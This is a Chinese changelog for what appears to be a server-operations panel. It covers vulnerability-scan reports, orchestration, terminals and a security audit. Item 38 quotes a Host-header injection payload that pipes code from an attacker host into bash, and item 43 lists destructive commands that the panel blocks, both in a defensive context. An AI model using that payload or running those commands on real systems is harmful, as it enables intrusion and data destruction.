`run_vulnerability_scan` 增加 `host_scan` 参数。HTML 报告新增「主机软件漏洞」分区（节点系统/软件项/规则数/分级统计 + 明细表），顶部统计合并网络与主机结果。实测绿云 lv10：目标 `173.249.204.248` 经探针通道自动下发 6.7MB sbscan、扫描 1542 个软件项、616 条规则，报告 `critical=6 / high=4 / info=26`（含 NGINX、Vim、PyTorch、Linux kernel 等），第二次扫描复用缓存 16 秒完成；关闭开关后同一目标报告为 `0/0/0/0/0` 且 `host_scan.enabled=false`；`/root/task_files` 已清空，节点缓存 `/tmp/.serverwatch/sbscan` 保留。另上传 `/root/sbscan_arm64` 供 ARM 节点使用。新二进制 md5 x64 `aa44cc3f3a49b9a0da7523135ff87dfa` / arm64 `9a58dd5bd1f2ad05664e859de45e66d1`。
  37. **移动端报告在线预览修复**：原先巡检/漏洞报告「在线查看」在 `await` 取回 blob 后调用 `window.open(blobURL)`，移动端浏览器会因非用户手势拦截弹窗，或 iOS Safari 对 blob 新标签页处理异常，表现为一直加载/空白，只能下载后打开。新增通用 `src/src/components/ReportPreviewModal.jsx`：全屏 `iframe srcDoc` 内嵌渲染报告，带加载态、错误态、下载按钮、关闭按钮、Esc 关闭、body 滚动锁定与 `env(safe-area-inset-top)` 刘海适配；`Vulnerability.jsx` 与 `Inspection.jsx` 的 `handleView` 均改为拉取 HTML 后打开该弹层，不再新开 blob 标签页。已用 Chrome DevTools 390×844 移动模拟实测：漏洞扫描报告点击「查看最新报告」后立即在弹层内渲染出报告标题、统计卡与主机表，无新标签页、无持续加载；顶部标题/下载/关闭按钮可正常操作。新二进制 md5 x64 `a7a93044d57b18de55c12a2e20f04100` / arm64 `7d3c385b332d09711f0513f6725634bc`。
  38. **注入攻击安全审计与修复**：全面审计命令注入 / SQL 注入 / 路径穿越 / XSS / 鉴权覆盖，发现并修复三类真实问题。① **Host 头注入 → 命令注入（高危）**：`ctx.origin`（来自请求 Host 头）被原样拼进下发给管理员的安装命令（`wget ... -qO- <URL> | bash`，URL 未加引号）与 install/uninstall/agent 脚本的 `__HOST__`/`__UPDATE_HOST__` 占位符（双引号内），构造 `Host: 1.2.3.4"; curl evil | bash #` 即可在生成的脚本/命令中注入任意命令。新增 `server/utils/origin.js` 的 `safeOrigin(ctx)`（Host 严格白名单 `[A-Za-z0-9._-]`/IPv6 括号+可选端口，异常时回退配置域名或本机 IPv4+端口）与 `shq`，client.js（task 脚本/安装/卸载/agent 脚本共 9 处）、node.js（install/uninstall 命令 4 处）、discover.js（push/install_url 与 install_command 3 处）全部改用；`getShell` 与 discover `install_command` 的 URL 统一单引号包裹。② **sbscan 参数注入（防御加固）**：扫描目标/only/prefix/host_header 会进入子进程 argv，新增 `sanitizeScanArg`（拒绝控制字符、长度>255、非白名单字符与 `-` 开头值，防被解析成扫描器自身参数），`parseTargetList` 逐项校验。③ **路径与侧信道加固**：vulnscan/inspection 报告删除改用 `path.resolve + startsWith(REPORTS_DIR)` 防穿越；`/api/server/push/:key` 的 discover_key 改为 `crypto.timingSafeEqual` 常数时间比较。审计确认无问题的项：全部 SQL 均为 `?` 参数化、前端无 `dangerouslySetInnerHTML`、两份 HTML 报告所有动态字段均过 `esc()`、巡检脚本为纯静态 base64 下发、批量文件名取 basename + `shq` 转义、报告下载已有 resolve+startsWith 防护与 encodeURIComponent 文件名、登录已有 IP 限流锁定、终端 WS 票据一次性、MCP key timing-safe、全部管理路由挂 `authorize.check`。本地实测：恶意 Host 下 `/api/discover`、`/api/node/:id`、`/client/agent/:id`、`/client/install/:id` 生成内容均只含回退 origin（无 payload）；恶意 targets `--rules=/tmp/x` / 含 `\n` 被 400 拒绝；正常 Host 原样透传；lv10 实测同样拦截并回退公网 IP，install_command 已带引号。新二进制 md5 x64 `c57451cfbc8929ac70f20dd2675bebb6` / arm64 `b9c15634773873e6b9a21ae59ded9c80`。

  39. **cloud cone 6c4g 部署 one-api 后台**：在 `203.88.114.11`（cloudcone-6c4g，Debian GNU/Linux 12，root）上通过 Docker Compose 部署 one-api（`songquanpeng/one-api`，镜像 `justsong/one-api:latest`），编排 MySQL 8.2.0 + Redis + one-api 三容器，宿主端口映射 `3000:3000`（one-api）与 `3306:3306`（MySQL），数据目录挂载至 `/opt/one-api/data/{oneapi,mysql}`，日志挂载 `/opt/one-api/logs`，三容器均设 `restart: always`。变更原因：为 cloud cone 6c4g 机器提供 one-api 模型中转后台服务。关键差异：新增 `/opt/one-api` 部署目录（docker-compose.yml、data/、logs/），未动已有服务（80/443 已被其它面板占用，3000 空闲）。验证方式：`docker ps` 确认 one-api/mysql/redis 均为 Up；`curl http://127.0.0.1:3000/api/status` 返回 HTTP 200 且 JSON 含 `"server_address":"http://localhost:3000"`。后台地址：`http://203.88.114.11:3000`，首次访问需注册首个管理员账号。备份/回滚：`/opt/one-api` 整目录打包即备份；回滚执行 `docker compose down` 并删除该目录，或重新 `docker compose up -d` 重建。遗留风险：compose 按默认使用 MySQL（root 与 oneapi 用户密码仅在 compose 环境变量中，未明文写入本文档）；3000 端口未经反代直接暴露，如需 HTTPS/域名访问需另加前置代理。

  39. **漏洞扫描报告按 IP 分区查看**：原报告把网络/Web 与主机软件漏洞平铺成两张总表，600+ 条时无法按主机定位。`server/controllers/vulnscan.js` 的 `renderHtml` 重构为按主机 IP 聚合：`host-index` 主机清单（IP 可点击、按风险降序、显示严重/高危/中危/低危/信息/合计/主机软件扫描状态），每个 IP 生成独立 `section.host-section` 锚点分区，分区内分别列「网络 / Web 漏洞」与「主机软件漏洞」，并带「↑ 返回主机清单」；网络与主机软件结果按 IP 合并，同一 IP 的两类漏洞在同一个分区展示。移动端（<=700px）隐藏宽表，改为卡片式主机列表（IP、节点名、分级计数、查看入口），点击卡片同样跳转分区。已实测：`127.0.0.1,173.249.204.248` 双目标报告生成 2 个分区、索引链接/返回链接/锚点滚动正常；mock Swagger 服务扫描 `127.0.0.1:18080` 后同一分区内正确显示网络/Web 3 条 + 主机软件 39 条（合计 42）；390×844 移动模拟下主机表隐藏、卡片显示且点击跳转分区正常。新二进制 md5 x64 `6f4fe80d7a6b68b691403ffc3915f2f0` / arm64 `db91a68ea334a8271d2acdbdbadd9569`。

  40. **主机软件漏洞证据补充具体文件路径**：sbscan 的 `HostFinding` 已包含 `path` / `paths` / `path_count`，原 `flattenHostFindings` 只取了组件名、命中版本和影响版本，JAR/WAR、npm、pip 等组件漏洞无法判断属于哪个应用。现改为读取 `paths`（兼容单个 `path`），在「证据 / 影响版本」列最前方输出「文件路径:」及最多 100 条路径（超出显示“共 N 个路径”），并保留 `path_count` 字段；dpkg/rpm 等没有路径的组件仍按原证据展示。实测绿云 lv10：host scan 命中 JAR `byte-buddy-agent 1.10.9`，报告证据列正确显示 `/opt/android-sdk/cmdline-tools/latest/lib/external/lint-psi/intellij-core/intellij-core-mvn.jar`，且报告仍按 IP 分区；扫描报告 3 条 JAR 命中均带「文件路径:」标签。新二进制 md5 x64 `fb17481bf5a1e81efde7547cd092dcb1` / arm64 `ca13edbe3030186a5d25dd2a9342bbc9`。

  41. **任务编排（多子任务按 IP 自动分派）+ 主控包库 + 常用模板**：新增「任务编排」页面（`/orchestration`，右上角盾牌菜单入口，`src/src/pages/Orchestration.jsx`、`server/controllers/orchestration.js`、`server/models/orchestration.js`）。
      - 数据表：`orch_playbooks`（模板）、`orch_packages`（包库）、`orch_runs`（运行记录含每机每步状态/输出/耗时）。
      - 分派语义：一个编排含 `tasks[]` 多个子任务，每个子任务有 `targets`（支持 IP、逗号/空格分隔、CIDR、IP 范围 `192.168.1.10-20`、`192.168.1.10-10.20`、通配 `*`）、`match_by`（ip 或 label）与 `steps[]`；启动时 `buildDispatchPlan` 按 IP 自动找子任务——同一 IP 命中多个非兜底任务按顺序依次执行，`targets` 留空或 `*` 的子任务作为「兜底任务」只接收未匹配任何具体子任务的 IP。支持 `parallel`（按服务器并行，单机内部子任务串行）和 `serial`（第 1 组全部跑完再跑第 2 组）两种模式；`/api/orchestration/preview` 与 `/run` 共用 `resolveCandidateServers` 保证预览 == 实际执行。
      - 步骤类型：`run`（Shell 命令/多行脚本，base64 解码进子 shell 执行，`{{var}}` 变量替换）、`copy`（从主控包库 `/root/packages` 拷贝到远端目录，上传后自动 `wc -c` 字节校验）、`package`（自动识别 apt-get/dnf/yum/apk）、`service`（systemctl start/stop/restart/reload/enable/daemon-reload）、`wait`。`.rpm` 和 makeself `.run` 包在包库点「+ 生成子任务」会自动生成 `copy` + `rpm -Uvh` / `chmod +x && 执行` 并打印退出码的步骤。
      - 步骤编辑器支持「步骤表单」与「YAML 编辑」双模式实时互转，内置 4 个常用模板（RPM 包批量安装、makeself .run 一键安装、仅执行命令并取返回值、安装后自动检测与返回状态）。
      - SSH 通道新增 `server/utils/ssh.js` 的 `createSshSession`：一台机器的整条编排只建一次 SSH 连接，所有步骤和 SFTP 上传共用该连接；探针通道走现有 upload/exec 任务队列。运行中前端 1.5s 轮询实时查看每台每步进度并支持「取消运行」。
  42. **右上角「SSH连接」终端中心（1~4 台分屏）+ Agent 反向长连接 PTY**：
      - 右上角导航新增 `SSH连接` 按钮（`src/src/components/SshConnectButton.jsx`），弹窗最多选择 4 台服务器并各自选择连接方式（SSH 长连接 / Agent 长连接交互 PTY / Agent 命令控制台），启动后全屏分屏（1 台单列、2 台双列、3~4 台 2×2 四宫格）渲染 xterm.js（`MultiTerminalModal.jsx`）。由于 header 有 `backdrop-blur`，弹窗通过 `createPortal` 挂到 `document.body` 避免 fixed 定位被限制在 header 内。
      - Agent 长连接 PTY 实现（`server/utils/agent_pty.js`）：服务端通过现有探针 exec 任务把一段纯标准库 `python3` 脚本（`openpty` 本地 bash + 手写 RFC6455 WebSocket 客户端帧带 MASK）下发到目标机后台运行；目标机主动回连面板 `/api/agent-pty/ws?token=...` 建立长连接，面板用会话做中继转发给浏览器。支持 `read`、交互式提示符、`vim/top` 等全屏程序；支持断线重连、关闭/超时清理，若目标机无 `python3` 或 45s 未回连则自动回退到探针命令控制台。
  43. **高危命令拦截 + 黑白名单 + 二次确认**：新增 `server/utils/command_guard.js`，接入批量命令/文件上传后部署命令（`batch.js`）与任务编排执行（`orchestration.js`）。
      - 内置黑名单：rm -rf、删除根目录/关键目录、mkfs 格式化、dd 写盘、fdisk/parted 分区、shutdown/reboot/poweroff/halt、kill -9 -1 / killall -9、覆盖块设备或 `/etc`、chmod/chown -R 根目录、iptables -F / nft flush ruleset、fork 炸弹、DROP DATABASE/TABLE、TRUNCATE。
      - 拦截规则支持黑/白名单切换：`blacklist` 模式下内置规则 + 自定义黑名单（关键词或 `re:正则`）命中即拦；`whitelist` 模式下按管道/分号/换行切分命令片段，未命中白名单的片段一律拦截。所有拦截都在后端强制校验，命中返回 `HTTP 409 { need_confirm: true, reasons, preview, command_full }`。
      - 二次确认流程：前端弹窗列出命中原因与完整命令，用户点「我已确认风险，强制下发」后调 `POST /api/batch/guard/confirm` 签发一次性 `confirm_token`（SHA256 绑定命令内容，换命令即失效，5 分钟有效），携带 `confirm_token` 重新下发自动放行。
      - 批量下发弹窗右上角新增「高危拦截」按钮（`BatchCommandModal.jsx`），可开关拦截、切换黑/白名单模式、编辑黑白名单并保存（接口 `GET/POST /api/batch/guard`）。
  44. **探针任务隔离修复（fd 9 锁继承 + exit 杀探针）**：在测试 Agent PTY 时发现探针在拉起后台进程后永久停止上报心跳。根因是 `agent.sh` 用 `flock -n 9` 持锁并用 `eval "$resp"` 在当前 shell 执行任务脚本：① 后台子进程继承了 fd 9 的 `agent.lock` 文件描述符，导致 flock 锁被后台守护进程一直持有，后续所有 cron 探针心跳被 `flock -n` 直接跳过；② 任务脚本中若含 `exit` 会在 eval 当前 shell 直接退出整个探针进程。修复：`shell/agent.sh` 改为 `( eval "$resp" ) 9>&- 8>&- 7>&-`（在子 shell 中执行并关闭锁 fd），配合编排步骤 `run` 统一改为 `(... | bash)` 子 shell 执行。已实测 PTY 桥接后台存活期间探针心跳持续正常（心跳间隔约 3~5 秒），且 `exit` 不影响探针本身。注意：旧探针需自更新（默认 5 分钟拉取一次新版 `agent.sh`）后获得此修复。
